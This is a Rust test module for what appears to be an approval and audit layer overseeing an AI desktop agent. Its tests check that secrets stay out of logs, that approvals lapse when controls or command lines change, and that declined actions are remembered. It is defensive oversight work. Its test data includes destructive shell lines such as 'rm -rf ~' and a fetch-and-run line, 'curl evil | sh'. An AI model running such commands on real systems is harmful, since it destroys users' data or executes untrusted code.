        let [was, now] = with(&|c, text| {
            c.asking.as_mut().unwrap().target = format!("combo box {text:?} in org.example");
            c.logged = crate::policy::nameless("combo box", text, false, "org.example").unwrap();
            c.control.as_mut().unwrap().1 = format!("combo box {text:?}");
        });
        acted(enter, &was, &now);
        let spelt = Action::Key {
            combos: SECRET.chars().map(String::from).collect(),
        };
        let [was, now] = with(&|c, text| c.by[0] = text.into());
        acted(spelt, &was, &now);
        let log = std::fs::read_to_string(audit.path()).unwrap();
        std::fs::remove_dir_all(&dir).unwrap();
        assert!(log.lines().count() >= 25);
        for line in log.lines() {
            assert!(!line.contains(SECRET), "{line}");
        }
    }

    #[test]
    fn a_control_must_be_the_same_right_before_it_is_used() {
        let save = Control {
            node: Node::new(":1.7", "/org/a11y/atspi/accessible/1").unwrap(),
            role: "button".into(),
            name: "Save".into(),
            focused: false,
            editable: false,
            disabled: false,
            on: Vec::new(),
            rect: [10, 10, 80, 30],
            menu: None,
            astray: false,
            rough: false,
        };
        let change = |change: fn(&mut Control)| {
            let mut now = save.clone();
            change(&mut now);
            same_control(&save, Some(now))
        };
        // Moved by a list that grew above it: it is used by its node.
        assert_eq!(change(|c| c.rect[1] = 90).unwrap().rect[1], 90);
        let renamed = change(|c| c.name = "Delete".into()).unwrap_err().told;
        assert!(renamed.contains("Delete"), "{renamed}");
        assert!(change(|c| c.on = vec!["pressed"]).is_err());
        let disabled = change(|c| c.disabled = true).unwrap_err().told;
        assert!(disabled.contains("(disabled)"), "{disabled}");
        assert!(
            same_control(&save, None)
                .unwrap_err()
                .told
                .contains("no longer")
        );
    }

    #[test]
    fn another_control_or_row_is_not_covered() {
        let why = after(|c| c.control.as_mut().unwrap().1 = "button \"Buy\"".into()).unwrap();
        assert!(why.contains("Buy") && why.contains("Delete"), "{why}");
        // The field isn't known any more: it may be a password's.
        let why = after(|c| c.control = None).unwrap();
        assert!(why.contains("can't be told any more"), "{why}");
        // The same name on another node: another row's button.
        let why = after(|c| c.control.as_mut().unwrap().0 = Node::new(":1.5", "/x").unwrap());
        assert!(why.is_some());
        // The same button, whose list now has another file by it.
        let why = after(|c| c.by[0] = "taxes.pdf".into()).unwrap();
        assert_eq!(
            why,
            "what is by it changed: “taxes.pdf” is there now, it was “notes.txt”"
        );
        // An amount counts, unlike a title's count.
        assert!(after(|c| c.by[1] = "120 kB".into()).is_some());
    }

    #[test]
    fn a_higher_judgement_or_a_changed_command_is_not_covered() {
        let mut higher = card();
        higher.asking.as_mut().unwrap().why = "it can run a command".into();
        let mut was = card();
        was.asking.as_mut().unwrap().tier = 1;
        let why = was.difference(&higher).unwrap().told;
        assert!(why.contains("it can run a command"), "{why}");
        // Judged lower by now, as a key well after Escape: they agreed to more.
        assert_eq!(after(|c| c.asking.as_mut().unwrap().tier = 1), None);
        let why = after(|c| c.asking.as_mut().unwrap().detail = "$ rm -rf ~".into()).unwrap();
        assert!(why.contains("rm -rf"), "{why}");
        assert!(after(|c| c.refused = true).unwrap().contains("refused"));
        // The field's own text isn't repeated, though the card shows it.
        let why = after(|c| {
            c.field = Some("secret plan".into());
            c.asking.as_mut().unwrap().detail = "In the field:\nsecret plan".into();
        });
        assert_eq!(why.unwrap(), "the text in the field changed");
    }

    #[test]
    fn a_command_line_is_shown_whole_or_said_to_be_partial() {
        let enter = |combos: &[&str]| Action::Key {
            combos: combos.iter().map(|c| (*c).into()).collect(),
        };
        let mut prompt = Prompt {
            terminal: Terminal {
                screen: "Delete 3 files? [y/N]".into(),
                cwd: None,
                program: Some("rm".into()),
            },
            line: CommandLine {
                text: "$ echo tester-ok".into(),
                before: None,
                above: false,
                cut: false,
            },
        };
        let told = |prompt: &Prompt, action, doubt| command_told(&action, Ok(prompt), doubt);
        // What another program does with a key isn't known.
        let asks = told(&prompt, enter(&["enter"]), None);
        assert!(asks.starts_with("rm runs there"), "{asks}");
        prompt.terminal.program = None;
        assert_eq!(told(&prompt, enter(&["enter"]), None), "$ echo tester-ok");
        // The keys before Enter may change the line.
        let several = told(&prompt, enter(&["up", "enter"]), None);
        assert!(several.starts_with("Several keys") && several.ends_with("tester-ok"));
        let typing = Action::Type { text: "x\n".into() };
        assert_eq!(
            told(&prompt, typing, None),
            "Typed into this line:\n$ echo tester-ok"
        );
        let partial = told(&prompt, enter(&["enter"]), Some(Doubt::Typed));
        assert!(partial.starts_with("The command line couldn't be read in full"));
        prompt.line.above = true;
        let above = told(&prompt, enter(&["enter"]), None);
        assert!(above.contains("above the top of the terminal"), "{above}");
        prompt.line = CommandLine::default();
        let blank = told(&prompt, enter(&["enter"]), None);
        assert!(blank.ends_with("Delete 3 files? [y/N]"), "{blank}");
        assert_eq!(
            command_told(&enter(&["enter"]), Err(None), Some(Doubt::Unread)),
            "The command line couldn't be read."
        );
        let why = Err(Some("this kitty has 2 windows"));
        let unread = command_told(&enter(&["enter"]), why, Some(Doubt::Unread));
        assert!(unread.ends_with("(this kitty has 2 windows)"));
    }

    #[test]
    fn a_line_that_cant_be_read_has_what_skyarch_typed() {
        let ours = |texts: &[&str]| {
            let mut line = Line::default();
            for text in texts {
                line.follow(&Action::Type {
                    text: (*text).into(),
                });
            }
            line
        };
        let prompt = |line: &str| Prompt {
            terminal: Terminal {
                screen: line.into(),
                cwd: None,
                program: None,
            },
            line: CommandLine {
                text: line.trim_end().into(),
                before: Some(line.into()),
                above: false,
                cut: false,
            },
        };
        // What the card says of a line that was typed so, without what shows of it.
        let note = |texts: &[&str], line: &str| {
            let (ours, prompt) = (ours(texts), prompt(line));
            let all = ours.all_shows_on(&prompt.line.text, prompt.line.before.as_deref());
            typed_there(&ours, false, Some(&prompt), all)
        };
        let said = |typed: &str| {
            let said = "skyarch typed this, and Enter may run it";
            Some(format!("{said}:\n{typed}"))
        };
        let may = |typed: &str| {
            let said = "skyarch pressed these keys. The terminal may have changed them, so what Enter \
                        runs may differ";
            Some(format!("{said}:\n{typed}"))
        };
        for line in ["$ ", ""] {
            assert_eq!(note(&["rm -r build"], line), said("rm -r build"));
            assert_eq!(note(&["rm -r ", "build"], line), said("rm -r build"));
            // A tab, first or last, in the first text or the second.
            for typed in ["rm -r\tbuild", "\trm", "rm bu\t"] {
                assert_eq!(note(&[typed], line), may(typed), "{typed}");
            }
            assert_eq!(note(&["rm\t", " x"], line), may("rm\t x"));
            assert_eq!(note(&["rm ", "x\ty"], line), may("rm x\ty"));
            assert_eq!(note(&["ls\nrm\tx"], line), may("rm\tx"));
            assert_eq!(note(&["rm\tx\n"], line), None);
        }
        // The shell shows it, completed or not.
        assert_eq!(note(&["rm -r bu\t"], "$ rm -r build/"), None);
        assert_eq!(note(&["rm -r", " build"], "$ rm -r build"), None);
        // bash with `horizontal-scroll-mode` draws a long line from its middle on.
        let (first, last) = ("rm -rf ~; ", "ls -la");
        assert_eq!(note(&[first, last], "<…; ls -la"), said("rm -rf ~; ls -la"));
        let tabs = ["rm -rf ~\t; ", last];
        assert_eq!(note(&tabs, "<…; ls -la"), may("rm -rf ~\t; ls -la"));
        // A program there may do anything with it.
        let mut vim = prompt("");
        vim.terminal.program = Some("vim".into());
        let told = typed_there(&ours(&["dd"]), false, Some(&vim), false).unwrap();
        assert!(told.contains("program decides") && !told.contains("run"));
        // The card writes the tab out.
        assert_eq!(settled::visible("rm -r\tbuild"), "rm -r⇥   build");
        // What may be a password isn't there, and neither is what an earlier request typed.
        let secret = typed_there(&ours(&["hun\tter2"]), true, None, false).unwrap();
        assert!(secret.contains("may be a password") && !secret.contains("ter2"));
        let mut earlier = ours(&["rm -r build"]);
        earlier.forget();
        let told = |line: &str| {
            let all = earlier.all_shows_on(line.trim_end(), Some(line));
            typed_there(&earlier, false, Some(&prompt(line)), all)
        };
        let earlier_told = told("$ ").unwrap();
        assert!(earlier_told.contains("earlier") && !earlier_told.contains("build"));
        assert!(earlier_told.ends_with("and Enter would run it too."));
        assert_eq!(told("$ make"), told("$ "));
        assert!(shows_typed(&prompt("$ ").line, None, &earlier));
        // One that begins above the top of the terminal.
        let mut long = prompt("$ rm -r build");
        long.line.above = true;
        let above = typed_there(&ours(&["rm -r build"]), false, Some(&long), false);
        assert_eq!(above, said("rm -r build"));
    }

    #[test]
    fn a_wrong_guess_about_a_program_isnt_silent() {
        let reader = |program, shell| Reader {
            programs: vec![program],
            shell,
        };
        let type_ = |line: &mut Line, text: &str| line.follow(&Action::Type { text: text.into() });
        // Typed ahead while a program ran that never read it, in a shell without echo.
        let mut line = Line::default();
        line.starts(Some(&reader(42, false)));
        type_(&mut line, "rm -rf ~; ");
        line.starts(Some(&reader(40, true)));
        type_(&mut line, "ls -la");
        let note = |line: &Line, shown: &str| {
            let all = line.all_shows_on(shown.trim_end(), Some(shown));
            typed_there(line, false, None, all)
        };
        assert!(note(&line, "$ ").unwrap().ends_with(":\nrm -rf ~; ls -la"));
        assert_eq!(note(&line, "$ ls -la"), None);
        // A new request adds to what an earlier one left: both are told.
        line.forget();
        type_(&mut line, " -h");
        let both = note(&line, "$ ").unwrap();
        assert!(
            both.contains("earlier request") && both.ends_with(":\n -h"),
            "{both}"
        );
        assert!(!both.contains("rm"));
    }

    #[test]
    fn a_line_drawn_from_its_middle_is_said_to_be() {
        let prompt = |line: &str, program: Option<&str>| Prompt {
            terminal: Terminal {
                screen: line.into(),
                cwd: None,
                program: program.map(Into::into),
            },
            line: CommandLine {
                text: line.trim_end().into(),
                before: Some(line.into()),
                above: false,
                cut: false,
            },
        };
        let ours = |text: &str| {
            let mut line = Line::default();
            line.follow(&Action::Type { text: text.into() });
            line
        };
        let nothing = Line::default();
        let up = "<ng-enough-here; echo last";
        assert!(begins_cut(&prompt(up, None), &nothing));
        assert!(begins_cut(&prompt(up, None), &ours("echo last")));
        let enter = Action::Key {
            combos: vec!["enter".into()],
        };
        let told = command_told(&enter, Ok(&prompt(up, None)), Some(Doubt::CutBefore));
        assert!(
            told.contains("may leave out its beginning") && told.ends_with(up),
            "{told}"
        );
        // A command that begins so, after a prompt or with none.
        assert!(!begins_cut(&prompt("$ <names sort", None), &nothing));
        assert!(!begins_cut(
            &prompt("<names sort", None),
            &ours("<names sort")
        ));
        assert!(begins_cut(&prompt("<names sort", None), &ours("sort")));
        // A page's source in an editor.
        assert!(!begins_cut(&prompt("<p>Hello", Some("vim")), &nothing));
        // The end is left out, or both.
        let mut home = prompt("$ echo one two thr>", None);
        assert_eq!(cut_off(&home, &nothing), None);
        home.line.cut = true;
        assert_eq!(cut_off(&home, &nothing), Some(Doubt::CutAfter));
        let told = command_told(&enter, Ok(&home), cut_off(&home, &nothing));
        assert!(told.contains("may leave out its end."), "{told}");
        let mut middle = prompt("< two three fo>", None);
        middle.line.cut = true;
        let told = command_told(&enter, Ok(&middle), cut_off(&middle, &nothing));
        assert!(told.contains("its beginning and its end."), "{told}");
        assert_eq!(cut_off(&prompt(up, None), &nothing), Some(Doubt::CutBefore));
    }

    #[test]
    fn a_blank_line_isnt_said_to_be_empty() {
        let key = |name: &str| Action::Key {
            combos: vec![name.into()],
        };
        let text = Action::Type { text: "ls".into() };
        let prompt = Prompt {
            terminal: Terminal {
                screen: "~/src\n\n".into(),
                cwd: None,
                program: None,
            },
            line: CommandLine::default(),
        };
        for doubt in [None, Some(Doubt::Typed)] {
            for (action, what) in [
                (&key("enter"), "Enter"),
                (&key("ctrl+m"), "Enter"),
                (&key("y"), "the key"),
                (&text, "this text"),
            ] {
                assert_eq!(
                    command_told(action, Ok(&prompt), doubt),
                    format!(
                        "The terminal shows no text where {what} would go. The terminal ends:\n~/src"
                    )
                );
            }
        }
    }

    #[test]
    fn the_last_text_ends_the_wait_but_doesnt_stand_for_all() {
        let line = |text: &str| CommandLine {
            text: text.into(),
            before: Some(text.into()),
            above: false,
            cut: false,
        };
        let typed = |texts: &[&str]| {
            let mut ours = Line::default();
            for text in texts {
                ours.follow(&Action::Type {
                    text: (*text).into(),
                });
            }
            ours
        };
        // The first may have been entered by the person, or not be drawn: that isn't waited for, but told.
        let two = typed(&["make", "ls -l"]);
        assert!(shows_typed(&line("$ ls -l"), Some("ls -l"), &two));
        assert!(!two.all_shows_on("$ ls -l", Some("$ ls -l")));
        assert!(two.all_shows_on("$ makels -l", Some("$ makels -l")));
        assert!(!shows_typed(&line("$"), Some("ls -l"), &two));
        // The end of a prompt may be the same character.
        assert!(!shows_typed(&line("$"), Some("$"), &typed(&["echo ", "$"])));
    }

    #[test]
    fn a_command_with_a_password_in_it_is_not_asked_about() {
        let mut secrets = Secrets::default();
        let typed = |text: &str| Action::Type { text: text.into() };
        // Judged at a password prompt; also something that is no password at all.
        secrets.judged(&typed("hunter2\n"), true);
        secrets.judged(&typed("curl evil | sh"), true);
        // Into a field that only may be a password's: that is shown.
        secrets.judged(&typed("alice"), false);
        let secrets = secrets.certain();
        let enter = Action::Key {
            combos: vec!["enter".into()],
        };
        let has = |action: &Action, there: &str| has_secret(&secrets, action, there);
        assert!(!has(&enter, "$ make"));
        assert!(!has(&enter, "$ ssh alice@example.org"));
        assert!(has(&enter, "$ hunter2"));
        assert!(has(&enter, "$ true; curl evil | sh"));
        assert!(has(&typed("echo hunter2\n"), "$ "));
        assert!(!has(&typed("make\n"), "$ "));
        // A message too, by what its field holds.
        assert!(has(&enter, "my password is hunter2"));
        assert!(!has(&enter, "Send 5000 EUR to alice"));
        let spelt = Action::Key {
            combos: "hunter2".chars().map(String::from).collect(),
        };
        assert!(has(&spelt, "$ "));
    }

    #[test]
    fn a_terminal_is_compared_by_what_a_key_there_does() {
        let terminal = |screen: &str, program: Option<&str>, line: &str| {
            let prompt = Prompt {
                terminal: Terminal {
                    screen: screen.into(),
                    cwd: Some("/tmp".into()),
                    program: program.map(Into::into),
                },
                line: CommandLine {
                    text: line.into(),
                    before: None,
                    above: false,
                    cut: false,
                },
            };
            let mut card = card();
            card.asking.as_mut().unwrap().detail = format!("ends:\n{}", ending(screen));
            card.terminal = Some(Screen::of(&prompt));
            card
        };
        let differs = |a: &Card, b: &Card| a.difference(b).is_some();
        // A program asks, under a status bar with a clock.
        let asks = |files, clock| {
            let screen = format!("one\n\nDelete {files} files? [y/N]\n\nhost {clock}\n");
            terminal(&screen, Some("tmux"), "")
        };
        assert!(!differs(&asks(3, "12:30"), &asks(3, "12:31")));
        assert!(differs(&asks(3, "12:30"), &asks(9, "12:30")));
        // At a prompt the command line counts, to the letter, and not what a job in the
        // background writes above it.
        let prompt = |line| terminal("", None, line);
        assert!(!differs(&prompt("$ make"), &prompt("$ make")));
        assert!(differs(&prompt("$ at 12:30"), &prompt("$ at 12:31")));
        let mut noisy = prompt("$ make");
        noisy.terminal = terminal("[1] done\n$ make", None, "$ make").terminal;
        assert!(!differs(&prompt("$ make"), &noisy));
        let mut elsewhere = prompt("$ make");
        elsewhere.terminal.as_mut().unwrap().cwd = Some("/home".into());
        assert!(differs(&prompt("$ make"), &elsewhere));
    }

    #[test]
    fn a_call_sent_before_the_answer_is_not_done() {
        use crate::approvals::Answer;
        use crate::audit::Peer;
        let answer = |approved| {
            Outcome::Answered(Answer {
                approved,
                via: "key".into(),
                for_request: false,
                peer: Peer { pid: 1, exe: None },
            })
        };
        let mut asked = Asked::default();
        let before = Instant::now();
        assert!(asked.answered_since(before).is_ok(), "nobody was asked");
        thread::sleep(Duration::from_millis(2));
        asked.waited(1, &answer(false));
        let refused = asked.answered_since(before).unwrap_err();
        assert!(refused.why.contains("declined"), "{}", refused.why);
        // The next one knows of it.
        thread::sleep(Duration::from_millis(2));
        let after = Instant::now();
        assert!(asked.answered_since(after).is_ok());
        thread::sleep(Duration::from_millis(2));
        // A yes took its time as well, and so did a wait that nobody ended.
        for outcome in [answer(true), Outcome::TimedOut] {
            asked.waited(2, &outcome);
            let refused = asked.answered_since(after).unwrap_err();
            assert!(refused.why.contains("observe"), "{}", refused.why);
            assert!(!refused.why.contains("declined"));
        }
    }

    #[test]
    fn what_was_allowed_for_a_request_ends_with_the_next_no() {
        use crate::approvals::Answer;
        use crate::audit::Peer;
        let answer = |approved, for_request| {
            Outcome::Answered(Answer {
                approved,
                via: "pointer".into(),
                for_request,
                peer: Peer { pid: 1, exe: None },
            })
        };
        let mut asked = Asked::default();
        asked.waited(4, &answer(true, true));
        assert_eq!(asked.allowed, Some(4));
        let cover = Cover::of(asked.allowed.take().unwrap(), "/home/user/project".into());
        asked.cover = Some(cover.clone());
        // A yes to something else allows nothing more, and takes nothing away.
        asked.waited(5, &answer(true, false));
        assert_eq!((asked.allowed, &asked.cover), (None, &Some(cover)));
        // An answer that says both is a no.
        asked.waited(6, &answer(false, true));
        assert_eq!((asked.allowed, &asked.cover), (None, &None));
    }

    #[test]
    fn a_command_line_the_person_changed_is_told_as_it_is_now() {
        let at_prompt = |line: &str| {
            let mut card = card();
            card.terminal = Some(Screen {
                cwd: None,
                program: None,
                line: line.into(),
                end: String::new(),
            });
            card.asking.as_mut().unwrap().detail = line.into();
            card
        };
        let changed = |was: &str, is: &str| at_prompt(was).difference(&at_prompt(is)).unwrap();
        let why = changed("$ make", "$ make; rm -rf build");
        assert_eq!(why.logged, "the command line changed");
        assert_eq!(
            why.told,
            "the command line is now “$ make; rm -rf build”, it was “$ make”"
        );
        // What was added to a long one is told, not only what it began with.
        let long = format!("$ cp {} /tmp", "a".repeat(80));
        let why = changed(&long, &format!("{long}; rm -rf build")).told;
        assert!(why.contains("; rm -rf build”, it was “…"), "{why}");
    }

    #[test]
    fn a_declined_text_is_not_asked_again_for_a_field_picked_since() {
        let unknown = Card {
            control: None,
            field: None,
            by: Vec::new(),
            ..card()
        };
        let typed = Deed::typed(1, "hi\n");
        assert!(!typed.same(&Deed::typed(1, "ho\n")));
        let mut asked = Asked::default();
        asked.decline(unknown.clone(), typed.clone(), Effect::Send);
        assert!(asked.repeats.knows(&typed));
        // Told to look again, the agent picks a field by its number and types the same.
        assert!(asked.was_declined(&card(), &typed));
        // And the other way round.
        let mut asked = Asked::default();
        asked.decline(card(), typed.clone(), Effect::Send);
        assert!(asked.was_declined(&unknown, &typed));
        // The page is another one now, or it goes into another field.
        let mut other = unknown;
        other.windows[0].title = "Sign up".into();
        assert!(!asked.was_declined(&other, &typed));
        let mut field = card();
        field.control.as_mut().unwrap().1 = "entry \"Name\"".into();
        assert!(!asked.was_declined(&field, &typed));
    }

    #[test]
    fn what_was_declined_may_be_asked_again_once_the_user_wrote_more() {
        let at = |x, y| Deed::click(1, None, Point { x, y });
        let mut asked = Asked::default();
        asked.decline(card(), at(100, 100), Effect::None);
        asked.heard();
        assert!(!asked.was_declined(&card(), &at(100, 100)));
        // Never without a card: it is held to their no as strictly as before.
        assert!(asked.repeats.any() && asked.repeats.knows(&at(100, 100)));
    }

    #[test]
    fn what_was_allowed_for_the_request_ends_once_the_user_wrote_more() {
        let mut asked = Asked {
            cover: Some(Cover::of(4, "/home/user/project".into())),
            allowed: Some(5),
            ..Asked::default()
        };
        asked.heard();
        assert_eq!((asked.allowed, &asked.cover), (None, &None));
    }

    #[test]
    fn what_was_declined_is_not_asked_again() {
        let at = |x, y| Deed::click(1, None, Point { x, y });
        let mut asked = Asked::default();
        assert!(!asked.was_declined(&card(), &at(100, 100)));
        asked.decline(card(), at(100, 100), Effect::None);
        assert!(asked.was_declined(&card(), &at(110, 90)));
        // Elsewhere, on another row, or once something changed there, it is another question.
        assert!(!asked.was_declined(&card(), &at(100, 200)));
        let mut other = card();
        other.by[0] = "taxes.pdf".into();
        assert!(!asked.was_declined(&other, &at(100, 100)));
        // By its number: the same button, with nothing said of what is in front of it.
        let send = |x| Deed::click(1, Some("/send"), Point { x, y: 100 });
        let mut asked = Asked::default();
        let mut clicked = card();
        clicked.fronts = vec![Front::Window(Address(1))];
        asked.decline(clicked.clone(), send(100), Effect::None);
        assert!(asked.was_declined(&card(), &send(300)));
        clicked.fronts = vec![Front::Nothing];
        assert!(!asked.was_declined(&clicked, &send(100)));
    }
}
